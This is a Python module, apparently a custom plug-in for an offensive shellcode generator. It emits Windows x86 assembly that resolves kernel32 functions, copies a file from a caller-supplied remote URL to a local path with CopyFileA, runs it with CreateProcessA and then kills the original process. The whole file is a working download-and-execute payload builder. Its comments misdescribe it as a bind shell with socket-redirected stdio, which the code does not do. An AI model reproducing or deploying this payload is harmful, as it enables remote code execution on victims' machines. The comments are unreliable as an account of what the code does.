"""Bring-your-own-shellcode example for ``shellcoder-v2.py --custom``.

This wrapper demonstrates the custom-module contract while reusing the
educational bind-shell builder as a starting point for further changes.
"""

from shellcode.payload_utils import (
  flatten_asm,
  format_shellcode_asm,
)
from shellcode.push_string import push_string
from shellcode.shellcode_helper import ShellcodeHelper

def copy_file_exec_shellcode(remote_url, local_file_path, bad_bytes=None):
  """Return bind-shell assembly using the standard custom-module signature.

  """
  var = ShellcodeHelper(bad_bytes=bad_bytes)

  # Add functions
  f_copy_file_a = "CopyFileA" # kernel32.dll
  f_term_process = "TerminateProcess" # kernel32.dll
  f_create_process = "CreateProcessA" # kernel32.dll

  for function_name in (
        f_copy_file_a,
        f_create_process,
        f_term_process
    ):
        var.add(function_name)

  # Add variables as needed

  v_remote_file_url = "szURL"
  v_local_file_path = "szFileName"

  v_startup_info = "lpStartupInfo"
  v_proc_info = "lpProcessInformation"

  var.add(v_remote_file_url)
  var.add(v_local_file_path)

  var.add(v_proc_info, reserve=0x20)
  var.add(v_startup_info, reserve=0x44)

  asm = [
    "start:",
    var.get_esp_setup()                    , # reserve scratch space for variables and temporary structures
    var.get_clear_variables()              , # zero the stack-backed variable area
    var.get_common_shellcode()             , # locate kernel32 and bootstrap resolver helpers

    # Directly after the common shellcode, the find function routine will look in kernel32.dll until the
    # next library is loaded
    "   resolve_symbols_kernel32:         ",
    var.find_function(f_term_process)      ,
    var.find_function(f_create_process),
    var.find_function(f_copy_file_a),

    "   create_file_paths:              ",
    push_string(local_file_path, target_reg="esi"),
    var.write_var(v_local_file_path, reg_src="esi"),
    push_string(remote_url, target_reg="edi"),
    var.write_var(v_remote_file_url, reg_src="edi"),
    "   call_copy_file_a:                    ",
    "       xor eax, eax                     ",
    "       push eax                         ",
    var.push_var_value(v_local_file_path, "ebx"),
    var.push_var_value(v_remote_file_url, "ebx"),
    var.call_function(f_copy_file_a),
    "   create_startupinfoa:                 ",  # set cb and STARTF_USESTDHANDLES in STARTUPINFOA
    "       xor eax, eax                    ;",
    "       mov al, 0x44                    ;",
        var.write_var(v_startup_info, "eax", 0x00),  # offset 0x00: cb = sizeof(STARTUPINFOA)
    "       add al, 0xBB                    ;",  # eax = 0xFF
    "       inc eax                         ;",  # eax = 0x100
        var.write_var(v_startup_info, "eax", 0x2C),  # offset 0x2C: dwFlags = 0x100

      "   call_createprocessa:                 ",  # spawn cmd.exe with inherited stdio redirected to the socket
      var.push_var_address(v_proc_info),  # lpProcessInformation = ptr to v_proc_info
      var.push_var_address(v_startup_info),  # lpStartupInfo = ptr to v_startup_info
      "       xor eax, eax                    ;",
      "       push eax                        ;",  # lpCurrentDirectory = NULL
      "       push eax                        ;",  # lpEnvironment = NULL
      "       push eax                        ;",  # dwCreationFlags = NULL
      "       inc eax                         ;",  #
      "       push eax                        ;",  # bInheritHandles = TRUE
      "       dec eax                         ;",  #
      "       push eax                        ;",  # lpThreadAttributes = NULL
      "       push eax                        ;",  # lpProcessAttributes = NULL
      var.push_var_value(v_local_file_path, "ebx"),
      "       push eax                        ;",  # lpApplicationName = NULL
      var.call_function(f_create_process),
    "   exec_shellcode:                   ",  # terminate the original thread/process context after the child is created
        "       xor ecx, ecx             ;",
        "       push ecx                 ;",
        "       push 0xffffffff          ;",
        var.call_function(f_term_process),
  ]
  return format_shellcode_asm("\n".join(flatten_asm(asm)))
